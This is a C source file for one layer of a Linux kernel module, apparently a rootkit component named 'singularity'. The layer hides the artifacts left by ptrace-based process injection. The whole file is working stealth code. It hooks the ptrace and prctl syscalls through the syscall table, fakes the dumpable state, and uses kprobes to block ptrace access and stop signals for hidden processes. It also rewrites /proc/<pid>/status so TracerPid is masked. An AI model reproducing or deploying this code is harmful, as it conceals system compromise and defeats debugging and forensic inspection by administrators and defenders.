// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 5: Ptrace Injection Artifact Hiding
 * 
 * CRITICAL LAYER - Ptrace-based injection leaves artifacts in /proc/pid/status
 * and other places. Complete hiding of all ptrace artifacts required.
 */

#include <linux/kernel.h>
#include <linux/seq_file.h>
#include <linux/string.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include <linux/version.h>
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4, 15, 0)
#include <linux/prctl.h>
#else
#include <uapi/linux/prctl.h>
#endif
#include <linux/ptrace.h>
#include <uapi/asm/unistd.h>
#include "singularity_core.h"

// ============================================================================
// Ptrace Artifact Patterns
// ============================================================================

// ============================================================================
// Ptrace Syscall Hooks
// ============================================================================

static sg_syscall_fn_t orig_ptrace;

static asmlinkage long hooked_ptrace(unsigned long a0, unsigned long a1,
				 unsigned long a2, unsigned long a3,
				 unsigned long a4, unsigned long a5)
{
	long request = a0;
	/*
	 * PTRACE_TRACEME ignores the pid argument and attaches the caller to
	 * its parent, so the protected task is current, not a1.
	 */
	pid_t pid = (request == PTRACE_TRACEME) ? current->tgid : (pid_t)a1;

	/*
	 * Only untrusted callers are stopped, and PTRACE_TRACEME is always
	 * allowed: it is the protected process asking its parent to trace it
	 * (debuggerd/crash_dump rely on the normal path).
	 */
	if (sg_untrusted_caller() && sg_entry_find_pid_any(pid) &&
	    (request == PTRACE_ATTACH || request == PTRACE_SEIZE ||
	     request == PTRACE_SYSCALL ||
	     request == PTRACE_PEEKTEXT || request == PTRACE_PEEKDATA ||
	     request == PTRACE_POKETEXT || request == PTRACE_POKEDATA)) {
		sg_forensic_log(current->pid, "ptrace", "blocked_request", (int)request);
		return -EPERM;
	}

	return orig_ptrace ? orig_ptrace(a0, a1, a2, a3, a4, a5) : -ENOSYS;
}

// ============================================================================
// Prctl Hooks for Ptrace Control
// ============================================================================

static sg_syscall_fn_t orig_prctl;

static asmlinkage long hooked_prctl(unsigned long a0, unsigned long a1,
				 unsigned long a2, unsigned long a3,
				 unsigned long a4, unsigned long a5)
{
	int option = a0;

	/*
	 * PR_SET_PTRACER and PR_SET_DUMPABLE used to return 0 without ever
	 * reaching the kernel.  The caller believes the state changed, the
	 * kernel never applied it, and debuggerd/crash_dump handshakes break.
	 * Only the read side is spoofed.
	 */
	if (sg_entry_find_pid_any(current->tgid) && option == PR_GET_DUMPABLE) {
		sg_forensic_log(current->pid, "prctl", "get_dumpable_spoofed", 0);
		return 1;
	}

	return orig_prctl ? orig_prctl(a0, a1, a2, a3, a4, a5) : -ENOSYS;
}

// ============================================================================
// Ptrace Access Checks
// ============================================================================

static int ptrace_access_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	struct task_struct *target = (struct task_struct *)PT_REGS_ARG0(regs);
	unsigned int mode = PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(target->pid) && (mode & PTRACE_MODE_READ)) {
		sg_forensic_log(current->pid, "ptrace_access", "read_blocked", target->pid);
		return 1;
	}
	return 0;
}

static int ptrace_may_access_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	struct task_struct *target = (struct task_struct *)PT_REGS_ARG0(regs);
	unsigned int mode = PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(target->pid) && (mode & PTRACE_MODE_READ)) {
		sg_forensic_log(current->pid, "ptrace_may_access", "blocked", target->pid);
		return 1;
	}
	return 0;
}

static int ptrace_attach_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "ptrace_attach", "probed", 0);
	}
	return 0;
}

static int ptrace_detach_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "ptrace_detach", "probed", 0);
	}
	return 0;
}

// ============================================================================
// Signal Handling (Ptrace uses SIGSTOP/SIGTRAP)
// ============================================================================

static int signal_ptrace_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	int sig = (int)PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(current->tgid) && (sig == SIGSTOP || sig == SIGTRAP)) {
		sg_forensic_log(current->pid, "signal", "ptrace_signal_blocked", sig);
		return 1;
	}
	return 0;
}

// ============================================================================
// Kprobe Definitions
// ============================================================================

/*
 * /proc/<pid>/status single_open filter: mask TracerPid (and PtraceScope).
 * Registered with SG_SINGLE_STATUS; runs after proc_pid_status emits output.
 */
static void sg_status_ptrace_filter(struct seq_file *m)
{
	char *tp;

	if (!m->buf || !m->count)
		return;

	tp = strnstr(m->buf, "TracerPid:\t", m->count);
	if (tp) {
		char *val = tp + strlen("TracerPid:\t");
		char *end = val;

		if (end < m->buf + m->count && *end != '0') {
			*end = '0';
			while (++end < m->buf + m->count &&
			       *end >= '0' && *end <= '9')
				*end = ' ';
			sg_forensic_log(current->pid, "proc_status",
					"masked_tracer_pid", 0);
		}
	}

	tp = strnstr(m->buf, "PtraceScope:\t", m->count);
	if (tp && tp + strlen("PtraceScope:\t") < m->buf + m->count) {
		tp[strlen("PtraceScope:\t")] = '0';
		sg_forensic_log(current->pid, "proc_status",
				"masked_ptrace_scope", 0);
	}
}

// ============================================================================
// Initialization
// ============================================================================

int l5_ptrace_init(void)
{
	sg_proc_single_register_layer(SG_SINGLE_STATUS, HK_FLAG_STATUS,
				      "status_ptrace", 5,
				      sg_status_ptrace_filter);

	if (g_syms.sys_call_table) {
#ifdef __NR_ptrace
		sg_install_hook("l5_ptrace", SG_HOOK_SYSCALL,
				(void *)(long)__NR_ptrace, hooked_ptrace,
				(void **)&orig_ptrace);
#endif
#ifdef __NR_prctl
		sg_install_hook("l5_prctl", SG_HOOK_SYSCALL,
				(void *)(long)__NR_prctl, hooked_prctl,
				(void **)&orig_prctl);
#endif
	}

	sg_install_hook("l5_ptrace_access", SG_HOOK_KPROBE,
			"ptrace_access_vm", ptrace_access_pre_handler, NULL);
	sg_install_hook("l5_ptrace_may_access", SG_HOOK_KPROBE,
			"ptrace_may_access", ptrace_may_access_pre_handler, NULL);
	sg_install_hook("l5_ptrace_attach", SG_HOOK_KPROBE,
			"ptrace_attach", ptrace_attach_pre_handler, NULL);
	sg_install_hook("l5_ptrace_detach", SG_HOOK_KPROBE,
			"ptrace_detach", ptrace_detach_pre_handler, NULL);
	sg_install_hook("l5_signal_ptrace", SG_HOOK_KPROBE,
			"send_signal", signal_ptrace_pre_handler, NULL);

	return 0;
}

void l5_ptrace_exit(void)
{
	sg_uninstall_hook("l5_signal_ptrace");
	sg_uninstall_hook("l5_ptrace_detach");
	sg_uninstall_hook("l5_ptrace_attach");
	sg_uninstall_hook("l5_ptrace_may_access");
	sg_uninstall_hook("l5_ptrace_access");
	sg_uninstall_hook("l5_prctl");
	sg_uninstall_hook("l5_ptrace");
	sg_proc_single_unregister(SG_SINGLE_STATUS, sg_status_ptrace_filter);
}